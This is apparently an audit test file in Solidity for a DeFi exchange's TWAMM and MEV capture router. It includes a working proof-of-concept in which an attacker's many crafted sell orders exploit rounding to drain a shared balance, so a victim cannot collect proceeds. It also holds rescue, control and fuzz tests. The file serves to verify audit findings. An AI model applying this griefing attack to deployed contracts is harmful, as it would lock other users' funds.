// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

// Prover 3: TWAMM pot (A-D01, F-D03), TWAMM math bounds (A-D03), MEVCaptureRouter native variant (E-D01).
// Uses reviewer F's deployment base (read-only import).

import {FBase} from "../F/FBase.sol";
import {MockERC20} from "../../../lib/solady/test/utils/mocks/MockERC20.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {OrderKey} from "../../../src/types/orderKey.sol";
import {createOrderConfig} from "../../../src/types/orderConfig.sol";
import {createConcentratedPoolConfig} from "../../../src/types/poolConfig.sol";
import {MIN_TICK, MAX_TICK, NATIVE_TOKEN_ADDRESS} from "../../../src/math/constants.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {
    SqrtRatio, MIN_SQRT_RATIO, MAX_SQRT_RATIO, toSqrtRatio
} from "../../../src/types/sqrtRatio.sol";
import {computeNextSqrtRatio, computeSqrtSaleRatio} from "../../../src/math/twamm.sol";
import {tickToSqrtRatio} from "../../../src/math/ticks.sol";
import {nextValidTime} from "../../../src/math/time.sol";
import {PoolBalanceUpdate} from "../../../src/types/poolBalanceUpdate.sol";
import {console2} from "forge-std/console2.sol";

contract P3TwammTest is FBase {
    using CoreLib for ICore;

    address lp = makeAddr("p3lp");
    address victim = makeAddr("p3victim");
    address attacker = makeAddr("p3attacker");

    function _saved0() internal view returns (uint128 s0) {
        (s0,) = ICore(payable(address(core))).savedBalances(address(twamm), token0, token1, bytes32(0));
    }

    function _pool() internal returns (PoolKey memory pk) {
        pk = twammPoolKey();
        fund(lp, 1e30);
        fund(victim, 1e30);
        fund(attacker, 1e30);
        positions.maybeInitializePool(pk, 0);
        vm.prank(lp);
        positions.mintAndDeposit(pk, MIN_TICK, MAX_TICK, 1e24, 1e24, 0);
    }

    function _attack(uint64 T, uint256 N) internal {
        uint64 end = T + 4096;
        OrderKey memory oka =
            OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, false, T, end)});
        uint256[] memory ids = new uint256[](N);
        uint112[] memory rates = new uint112[](N);
        for (uint256 i; i < N; i++) {
            vm.prank(attacker);
            (ids[i], rates[i]) = orders.mintAndIncreaseSellAmount(oka, uint112(4 * 1e18 + 2), type(uint112).max);
        }
        vm.warp(T + 1024);
        for (uint256 i; i < N; i++) {
            vm.prank(attacker);
            try orders.decreaseSaleRate(ids[i], oka, rates[i]) {}
            catch {
                vm.prank(attacker);
                orders.decreaseSaleRate(ids[i], oka, rates[i] - 1);
            }
        }
    }

    // A-D01 / F-D03: many crafted token0-seller orders over-refund (ceil) from the shared pot; the opposite-side
    // (token1 seller, paid in token0) victim's collectProceeds reverts, also after the victim's order ends.
    function test_P3_A_D01_F_D03_oppositeSideCollectBricked() public {
        _pool();
        uint64 T = uint64(1 << 20);
        OrderKey memory okv =
            OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, true, T, T + 65536)});
        vm.prank(victim);
        (uint256 idv,) = orders.mintAndIncreaseSellAmount(okv, uint112(1e18), type(uint112).max);

        _attack(T, 20);

        (,,, uint128 owed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idv, okv);
        uint128 pot = _saved0();
        console2.log("victim owed token0", owed);
        console2.log("pot token0        ", pot);
        assertLt(pot, owed, "pot short of victim proceeds");
        vm.prank(victim);
        vm.expectRevert(bytes4(0x1293d6fa)); // SavedBalanceOverflow()
        orders.collectProceeds(idv, okv);

        // quiet pool: after the victim's order fully ends, still reverts
        vm.warp(T + 65536 + 10);
        (,,, owed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idv, okv);
        pot = _saved0();
        console2.log("after end: owed / pot", owed, pot);
        vm.prank(victim);
        vm.expectRevert(bytes4(0x1293d6fa));
        orders.collectProceeds(idv, okv);
    }

    // observation: the victim (or anyone) can unbrick by adding a tiny token0 sell order that tops the pot up
    function test_P3_A_D01_rescueByTinyDeposit() public {
        _pool();
        uint64 T = uint64(1 << 20);
        OrderKey memory okv =
            OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, true, T, T + 65536)});
        vm.prank(victim);
        (uint256 idv,) = orders.mintAndIncreaseSellAmount(okv, uint112(1e18), type(uint112).max);
        _attack(T, 20);
        vm.warp(T + 65536 + 10);
        (,,, uint128 owed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idv, okv);
        uint256 t = T + 65536 + 10;
        uint64 e = uint64(nextValidTime(t, t + 100_000));
        OrderKey memory okr =
            OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, false, 0, e)});
        uint256 b = bal0(victim);
        vm.prank(victim);
        orders.mintAndIncreaseSellAmount(okr, uint112(1e6), type(uint112).max);
        vm.prank(victim);
        uint128 got = orders.collectProceeds(idv, okv);
        assertEq(got, owed, "rescued after a tiny token0 order");
        console2.log("rescue cost token0 (deposited, still refundable later)", b + got - bal0(victim));
    }

    // control: same victim with no griefer collects
    function test_P3_A_D01_control() public {
        _pool();
        uint64 T = uint64(1 << 20);
        OrderKey memory okv =
            OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, true, T, T + 65536)});
        vm.prank(victim);
        (uint256 idv,) = orders.mintAndIncreaseSellAmount(okv, uint112(1e18), type(uint112).max);
        vm.warp(T + 1024);
        (,,, uint128 owed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idv, okv);
        vm.prank(victim);
        assertEq(orders.collectProceeds(idv, okv), owed);
    }

    // A-D03: computeNextSqrtRatio stays inside [MIN_SQRT_RATIO, MAX_SQRT_RATIO] for all extreme inputs
    function testFuzz_P3_A_D03_nextSqrtRatioBounded(
        uint256 sqrtRatioRaw,
        uint128 liquidity,
        uint112 r0,
        uint112 r1,
        uint32 dt,
        uint64 fee
    ) public pure {
        r0 = uint112(bound(r0, 1, type(uint112).max));
        r1 = uint112(bound(r1, 1, type(uint112).max));
        uint256 lo = SqrtRatio.unwrap(MIN_SQRT_RATIO);
        uint256 hi = SqrtRatio.unwrap(MAX_SQRT_RATIO);
        SqrtRatio s = toSqrtRatio(bound(sqrtRatioRaw, MIN_SQRT_RATIO.toFixed(), MAX_SQRT_RATIO.toFixed()), false);
        if (SqrtRatio.unwrap(s) < lo) s = MIN_SQRT_RATIO;
        SqrtRatio n = computeNextSqrtRatio(s, liquidity, r0, r1, dt, fee);
        assertTrue(n.isValid(), "invalid sqrt ratio");
        assertGe(SqrtRatio.unwrap(n), lo);
        assertLe(SqrtRatio.unwrap(n), hi);
    }

    function test_P3_A_D03_extremeCorners() public pure {
        uint112 M = type(uint112).max;
        SqrtRatio[2] memory starts = [MIN_SQRT_RATIO, MAX_SQRT_RATIO];
        uint112[2][2] memory rates = [[uint112(1), M], [M, uint112(1)]];
        uint128[3] memory liqs = [uint128(0), uint128(1), type(uint128).max];
        uint32[2] memory dts = [uint32(1), type(uint32).max];
        for (uint256 a; a < 2; a++) {
            for (uint256 b; b < 2; b++) {
                for (uint256 c; c < 3; c++) {
                    for (uint256 d; d < 2; d++) {
                        SqrtRatio n = computeNextSqrtRatio(starts[a], liqs[c], rates[b][0], rates[b][1], dts[d], 0);
                        assertTrue(n.isValid());
                    }
                }
            }
        }
    }

    // E-D01: MEVCaptureRouter native token0 exact-in when price already sits at the limit
    function test_P3_E_D01_mevRouterNativeAtLimit() public {
        PoolKey memory pk = PoolKey({
            token0: NATIVE_TOKEN_ADDRESS,
            token1: token1,
            config: createConcentratedPoolConfig(FEE_30BPS, 100, address(mev))
        });
        fund(lp, 1e30);
        fund(attacker, 1e30);
        positions.maybeInitializePool(pk, 0);
        vm.deal(lp, 100 ether);
        vm.prank(lp);
        positions.mintAndDeposit{value: 100 ether}(pk, -10000, 10000, 100 ether, 100 ether, 0);

        SqrtRatio limit = tickToSqrtRatio(-1000);
        vm.deal(attacker, 50 ether);
        vm.prank(attacker);
        router.swap{value: 50 ether}(pk, false, int128(50 ether), limit, uint256(0), type(int256).min);
        vm.prank(attacker);
        router.refundNativeToken();
        assertEq(SqrtRatio.unwrap(ICore(payable(address(core))).poolState(pk.toPoolId()).sqrtRatio()), SqrtRatio.unwrap(limit));

        uint256 coreBefore = address(core).balance;
        vm.deal(victim, 1 ether);
        vm.startPrank(victim);
        bool ok;
        try router.swap{value: 1 ether}(pk, false, int128(1 ether), limit, uint256(0), int256(0)) {
            ok = true;
        } catch (bytes memory err) {
            console2.logBytes(err);
        }
        vm.stopPrank();
        console2.log("victim no-op swap via MEVCaptureRouter succeeded?", ok);
        assertFalse(ok, "no-op native swap reverts (no ETH stranded)");
        assertEq(victim.balance, 1 ether, "victim keeps ETH");
        assertEq(address(core).balance, coreBefore);

        // partial fill near limit refunds the unused ETH
        vm.prank(attacker);
        router.swap(pk, true, int128(1 ether), SqrtRatio.wrap(0), uint256(0), type(int256).min); // push price up a bit
        vm.prank(victim);
        PoolBalanceUpdate bu = router.swap{value: 1 ether}(pk, false, int128(1 ether), limit, uint256(0), int256(0));
        uint256 used = uint256(int256(bu.delta0()));
        console2.log("ETH used / refunded", used, victim.balance);
        assertEq(victim.balance, 1 ether - used, "unused ETH refunded");
    }
}
